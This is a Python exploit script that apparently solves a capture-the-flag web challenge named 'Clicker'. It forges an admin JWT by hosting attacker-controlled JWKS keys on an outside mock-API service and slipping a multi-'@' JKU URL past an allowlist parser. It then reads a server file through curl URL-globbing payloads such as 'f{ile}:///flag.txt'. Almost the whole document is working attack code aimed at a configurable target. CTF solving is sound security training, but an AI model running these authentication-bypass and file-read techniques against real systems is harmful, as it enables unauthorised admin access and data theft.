#!/usr/bin/env python3
"""
Clicker CTF solver:
1) Forge admin JWT via JKU whitelist parsing bug (multiple '@').
2) Read local flag file via curl protocol filter bypass (URL globbing: f{ile}:///...).
"""

from __future__ import annotations

import argparse
import asyncio
import base64
import json
import random
import re
import sys
import time
import uuid
from dataclasses import dataclass
from typing import Any, Optional
from urllib.parse import urlsplit, urlunsplit

import httpx
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.asymmetric import rsa


def log(msg: str) -> None:
    print(msg, flush=True)


def eprint(msg: str) -> None:
    print(msg, file=sys.stderr, flush=True)


def b64url_int(n: int) -> str:
    raw = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def b64url(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def jwt_rs256_encode(private_key: Any, kid: str, payload: dict[str, Any]) -> str:
    # Avoid PyJWT dependency (name-collision prone: `pip install jwt` != PyJWT).
    header = {"alg": "RS256", "typ": "JWT", "kid": kid}

    header_json = json.dumps(header, separators=(",", ":"), sort_keys=True).encode()
    payload_json = json.dumps(payload, separators=(",", ":"), sort_keys=True).encode()

    signing_input = f"{b64url(header_json)}.{b64url(payload_json)}".encode()
    sig = private_key.sign(signing_input, padding.PKCS1v15(), hashes.SHA256())
    return f"{signing_input.decode()}.{b64url(sig)}"


def build_base_url(args: argparse.Namespace) -> str:
    if args.base_url:
        return args.base_url.rstrip("/")
    return f"{args.scheme}://{args.host}:{args.port}"


class AsyncRequester:
    def __init__(
        self,
        base_url: str,
        timeout: float,
        retries: int,
        backoff: float,
        rate_limit: float,
        concurrency: int,
        proxy: Optional[str],
        verify_tls: bool,
    ) -> None:
        self.base_url = base_url.rstrip("/")
        self.timeout = timeout
        self.retries = max(1, retries)
        self.backoff = max(0.0, backoff)
        self.rate_limit = max(0.0, rate_limit)
        self.min_interval = 1.0 / self.rate_limit if self.rate_limit > 0 else 0.0
        self.sem = asyncio.Semaphore(max(1, concurrency))
        self._rate_lock = asyncio.Lock()
        self._last_req = 0.0

        kwargs: dict[str, Any] = {"verify": verify_tls, "timeout": timeout, "follow_redirects": False}
        if proxy:
            kwargs["proxy"] = proxy
        self.client = httpx.AsyncClient(**kwargs)

    async def close(self) -> None:
        await self.client.aclose()

    async def _pace(self) -> None:
        if self.min_interval <= 0:
            return
        async with self._rate_lock:
            now = time.monotonic()
            delay = self.min_interval - (now - self._last_req)
            if delay > 0:
                await asyncio.sleep(delay)
            self._last_req = time.monotonic()

    async def request(self, method: str, path_or_url: str, **kwargs: Any) -> httpx.Response:
        if path_or_url.startswith("http://") or path_or_url.startswith("https://"):
            url = path_or_url
        else:
            url = f"{self.base_url}{path_or_url}"

        last_exc: Optional[Exception] = None
        for attempt in range(1, self.retries + 1):
            try:
                await self._pace()
                async with self.sem:
                    resp = await self.client.request(method, url, **kwargs)
                if resp.status_code >= 500 and attempt < self.retries:
                    sleep_s = self.backoff * (2 ** (attempt - 1)) + random.random() * 0.15
                    await asyncio.sleep(sleep_s)
                    continue
                return resp
            except (httpx.TimeoutException, httpx.TransportError) as exc:
                last_exc = exc
                if attempt >= self.retries:
                    break
                sleep_s = self.backoff * (2 ** (attempt - 1)) + random.random() * 0.15
                await asyncio.sleep(sleep_s)
        if last_exc:
            raise last_exc
        raise RuntimeError("request failed without exception")


@dataclass
class ForgeResult:
    token: str
    bypass_jku: str
    hosted_jwks_url: str


def make_keys() -> tuple[Any, dict[str, Any], str]:
    kid = f"kid-{uuid.uuid4().hex[:8]}"
    private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    public_numbers = private_key.public_key().public_numbers()
    jwk = {
        "kty": "RSA",
        "kid": kid,
        "use": "sig",
        "alg": "RS256",
        "n": b64url_int(public_numbers.n),
        "e": b64url_int(public_numbers.e),
    }
    return private_key, jwk, kid


async def create_hosted_jwks(requester: AsyncRequester, mocker_api_url: str, jwk: dict[str, Any]) -> str:
    payload = {
        "type": "open",
        "method": "GET",
        "statusCode": 200,
        "responseBody": {"keys": [jwk]},
        "headers": {"Content-Type": "application/json"},
    }
    resp = await requester.request("POST", mocker_api_url, json=payload)
    if resp.status_code not in (200, 201):
        raise RuntimeError(f"mocker endpoint creation failed: HTTP {resp.status_code} - {resp.text[:300]}")
    data = resp.json()
    endpoint = data.get("endpoint") or {}
    url = endpoint.get("url")
    if not url:
        raise RuntimeError(f"unexpected mocker response: {data}")
    return str(url)


def build_bypass_jku(real_jwks_url: str, allowed_host: str, user_prefix: str, jku_tail: str) -> str:
    parts = urlsplit(real_jwks_url)
    if not parts.scheme or not parts.netloc:
        raise ValueError(f"invalid JWKS URL: {real_jwks_url}")

    query = parts.query
    if jku_tail:
        query = f"{query}&{jku_tail}" if query else jku_tail

    # Target parser keeps only split('@')[1], while real URL parser uses last '@' for host.
    bypass_netloc = f"{user_prefix}@{allowed_host}@{parts.netloc}"
    bypass = urlunsplit((parts.scheme, bypass_netloc, parts.path, query, ""))
    return bypass


def forge_admin_token(private_pem: bytes, kid: str, bypass_jku: str) -> str:
    payload: dict[str, Any] = {
        "user_id": 1,
        "username": "admin",
        "is_admin": True,
        "jku": bypass_jku,
        "exp": int(time.time()) + 24 * 60 * 60,
    }
    return jwt_rs256_encode(private_pem, kid, payload)


async def verify_admin(requester: AsyncRequester, token: str) -> tuple[bool, str]:
    resp = await requester.request("GET", "/api/admin/settings", headers={"Authorization": f"Bearer {token}"})
    if resp.status_code == 200:
        return True, resp.text[:300]
    return False, f"HTTP {resp.status_code}: {resp.text[:300]}"


def globbing_file_payloads(flag_path: str) -> list[str]:
    normalized = flag_path if flag_path.startswith("/") else f"/{flag_path}"
    candidates = [
        f"f{{ile}}://{normalized}",
        f"fi{{le}}://{normalized}",
        f"f{{ile://}}{normalized}",
        f"f{{ile}}:{{//{normalized}}}",
    ]
    out: list[str] = []
    seen = set()
    for c in candidates:
        if c not in seen:
            seen.add(c)
            out.append(c)
    return out


@dataclass
class FlagHit:
    flag: str
    payload_url: str
    downloaded_file: str
    download_status: int
    fetch_status: int


async def try_download_once(
    requester: AsyncRequester,
    token: str,
    payload_url: str,
    flag_re: re.Pattern[str],
    idx: int,
) -> Optional[FlagHit]:
    filename = f"flag_{idx}_{uuid.uuid4().hex[:8]}.txt"
    headers = {"Authorization": f"Bearer {token}"}
    body = {"url": payload_url, "filename": filename, "title": f"probe-{idx}", "type": "image"}

    dl = await requester.request("POST", "/api/admin/download", headers=headers, json=body)
    if dl.status_code != 200:
        return None

    fetch = await requester.request("GET", f"/static/{filename}")
    if fetch.status_code != 200:
        return None

    m = flag_re.search(fetch.text)
    if not m:
        return None

    return FlagHit(
        flag=m.group(0),
        payload_url=payload_url,
        downloaded_file=f"/static/{filename}",
        download_status=dl.status_code,
        fetch_status=fetch.status_code,
    )


async def get_flag(
    requester: AsyncRequester,
    token: str,
    flag_path: str,
    flag_regex: str,
    concurrency: int,
    safe_mode: bool,
) -> Optional[FlagHit]:
    pattern = re.compile(flag_regex)
    payloads = globbing_file_payloads(flag_path)
    log(f"[*] trying {len(payloads)} file-payload variants")

    if safe_mode or concurrency <= 1:
        for idx, payload in enumerate(payloads, start=1):
            hit = await try_download_once(requester, token, payload, pattern, idx)
            if hit:
                return hit
        return None

    tasks = [try_download_once(requester, token, payload, pattern, i + 1) for i, payload in enumerate(payloads)]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    for r in results:
        if isinstance(r, FlagHit):
            return r
    return None


async def optional_login_probe(requester: AsyncRequester, username: str, password: str) -> None:
    payload = {"username": username, "password": password}
    await requester.request("POST", "/api/register", json=payload)
    resp = await requester.request("POST", "/api/login", json=payload)
    if resp.status_code not in (200, 401, 400):
        eprint(f"[!] login probe unusual status: {resp.status_code}")


async def run(args: argparse.Namespace) -> int:
    base_url = build_base_url(args)
    verify_tls = not args.no_verify_tls

    if args.safe:
        args.concurrency = 1
        args.rate_limit = min(args.rate_limit, 2.0)

    requester = AsyncRequester(
        base_url=base_url,
        timeout=args.timeout,
        retries=args.retries,
        backoff=args.backoff,
        rate_limit=args.rate_limit,
        concurrency=args.concurrency,
        proxy=args.proxy,
        verify_tls=verify_tls,
    )

    try:
        log(f"[*] target: {base_url}")

        # Fast endpoint sanity checks.
        root_task = requester.request("GET", "/")
        jwks_task = requester.request("GET", "/jwks.json")
        root_resp, jwks_resp = await asyncio.gather(root_task, jwks_task)
        if root_resp.status_code != 200:
            eprint(f"[!] root endpoint failed: HTTP {root_resp.status_code}")
            return 2
        if jwks_resp.status_code != 200:
            eprint(f"[!] /jwks.json failed: HTTP {jwks_resp.status_code}")
            return 2
        log("[+] endpoint check passed")

        if args.username and args.password:
            log("[*] running optional register/login probe")
            await optional_login_probe(requester, args.username, args.password)

        private_key, jwk, kid = make_keys()
        log("[*] generated attacker RSA key pair")

        if args.jwks_url:
            hosted_jwks = args.jwks_url
            log(f"[*] using provided JWKS URL: {hosted_jwks}")
        else:
            log("[*] creating hosted JWKS endpoint")
            hosted_jwks = await create_hosted_jwks(requester, args.mocker_api_url, jwk)
            log(f"[+] hosted JWKS URL: {hosted_jwks}")

        bypass_jku = build_bypass_jku(
            real_jwks_url=hosted_jwks,
            allowed_host=args.allowed_host,
            user_prefix=args.user_prefix,
            jku_tail=args.jku_tail,
        )
        log(f"[*] bypass jku: {bypass_jku}")

        token = forge_admin_token(private_key, kid, bypass_jku)
        ok, admin_msg = await verify_admin(requester, token)
        if not ok:
            eprint(f"[!] admin verification failed: {admin_msg}")
            return 3
        log("[+] admin access confirmed via forged JWT")

        if args.check:
            log("[+] CHECK mode success: exploit preconditions validated")
            return 0

        if args.dry_run:
            log("[+] DRY-RUN mode: skipping flag download phase")
            for p in globbing_file_payloads(args.flag_path):
                log(f"    candidate payload: {p}")
            return 0

        hit = await get_flag(
            requester=requester,
            token=token,
            flag_path=args.flag_path,
            flag_regex=args.flag_regex,
            concurrency=args.concurrency,
            safe_mode=args.safe,
        )
        if not hit:
            eprint("[!] exploit chain reached admin but flag was not extracted")
            return 4

        log("")
        log("[+] FLAG FOUND")
        log(f"FLAG={hit.flag}")
        log(f"EVIDENCE=payload:{hit.payload_url} download:{hit.download_status} fetch:{hit.fetch_status} file:{hit.downloaded_file}")
        return 0

    finally:
        await requester.close()


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description="CTF clicker solver (JWT JKU bypass + curl globbing bypass).")
    p.add_argument("--base-url", default="", help="Full base URL, e.g. http://challenges.1pc.tf:34000")
    p.add_argument("--scheme", default="http", choices=["http", "https"], help="Used when --base-url is not set")
    p.add_argument("--host", default="challenges.1pc.tf")
    p.add_argument("--port", type=int, default=22072)

    p.add_argument("--username", default="", help="Optional probe user")
    p.add_argument("--password", default="", help="Optional probe password")

    p.add_argument("--timeout", type=float, default=10.0)
    p.add_argument("--retries", type=int, default=3)
    p.add_argument("--backoff", type=float, default=0.6)
    p.add_argument("--rate-limit", type=float, default=4.0, help="Requests/second (0 disables pacing)")
    p.add_argument("--concurrency", type=int, default=4)
    p.add_argument("--proxy", default="", help="Proxy URL, e.g. http://127.0.0.1:8080")
    p.add_argument("--no-verify-tls", action="store_true")
    p.add_argument("--safe", action="store_true", help="Safer mode: low rate and no parallel payloading")

    p.add_argument("--check", action="store_true", help="Validate exploit path up to admin access only")
    p.add_argument("--dry-run", action="store_true", help="Show payloads and stop before file read")

    p.add_argument("--mocker-api-url", default="https://free.mockerapi.com/api/endpoints")
    p.add_argument("--jwks-url", default="", help="Use an existing public JWKS URL instead of creating one")
    p.add_argument("--allowed-host", default="localhost", help="Host expected by target allowlist")
    p.add_argument("--user-prefix", default="a", help="Username part used before @allowed-host@real-host")
    p.add_argument("--jku-tail", default="x=jwks.json", help="Ensures target parser sees path ending with jwks.json")

    p.add_argument("--flag-path", default="/flag.txt", help="Server-side path to flag file")
    p.add_argument("--flag-regex", default=r"C2C\{[^}\r\n]+\}")
    return p.parse_args()


def main() -> int:
    args = parse_args()
    if not args.base_url and not args.host:
        eprint("[!] provide --base-url or --host")
        return 1
    if args.proxy == "":
        args.proxy = None
    try:
        return asyncio.run(run(args))
    except KeyboardInterrupt:
        eprint("[!] interrupted")
        return 130


if __name__ == "__main__":
    raise SystemExit(main())

